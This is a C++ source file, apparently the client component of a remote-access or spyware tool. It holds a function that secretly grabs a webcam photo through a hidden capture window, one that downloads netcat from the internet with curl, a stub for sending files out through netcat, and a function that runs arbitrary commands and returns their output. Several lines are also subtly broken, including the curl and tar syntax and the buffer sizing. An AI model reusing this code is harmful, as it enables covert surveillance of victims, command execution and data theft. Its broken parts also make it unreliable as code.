#include "ClientNeed.h"

/*std::string GetConsoleContent() {
	HANDLE handle = GetStdHandle(STD_OUTPUT_HANDLE);
	if (handle == INVALID_HANDLE_VALUE) return "INVALID_HANDLE_VALUE";
	CONSOLE_SCREEN_BUFFER_INFO csbi;
	if (!GetConsoleScreenBufferInfo(handle, &csbi)) return "GetConsoleScreenBufferInfoError";
	COORD cursorPos = csbi.dwCursorPosition;
	DWORD totalChars = (csbi.dwSize.X * cursorPos.Y) + cursorPos.X;

	if (totalChars == 0) return "";

	std::vector<char> buffer(totalChars + 1, 0);
	COORD startCoord = { 0, 0 };
	DWORD charsRead = 0;

	if (ReadConsoleOutputCharacterA(handle, buffer.data(), totalChars, startCoord, &charsRead)) {
		buffer[charsRead] = '\0';
		return std::string(buffer.data(), charsRead);
	}
	return "";
}*/

// 获取输出


int TakePhoto() {
	HWND hwnd = capCreateCaptureWindow(L"Camera",
		WS_CHILD,0,0,0,0,GetDesktopWindow(),0);
	if (capDriverConnect(hwnd, 0)) {
		Sleep(1000); // 等待摄像头初始化
		capGrabFrame(hwnd);
		capFileSaveDIB(hwnd, L"photo.bmp");
		capDriverDisconnect(hwnd);
	}
	else {
		std::cout << "Failed to connect to camera." << std::endl;
		return -1;
	}
	return 0;
}

// netcat安装
int nc_Install() {
	system("curl -O \"netcat.zip\" https://eternallybored.org/misc/netcat/netcat-win32-1.11.zip");
	system("tar -xzf netcat.zip");
	if (std::filesystem::exists(".\\netcat-1.11\\nc.exe")) {
		return 0;
	}
	else {
		return -1;
	}
}

// nc传输文件实现
bool Send_File(const std::string& filePath) {
	
}

std::string CommandRun(const std::string& command) {
	FILE* pipe = _popen(command.c_str(), "r");
	if (pipe == nullptr) {
		return "popen failed!";
	}
	std::vector<char> buffer(1024, 0);
	std::string output;
	while (fgets(buffer.data(), sizeof(buffer), pipe)) {
		output += buffer.data();
	}
	_pclose(pipe);
	return output;
}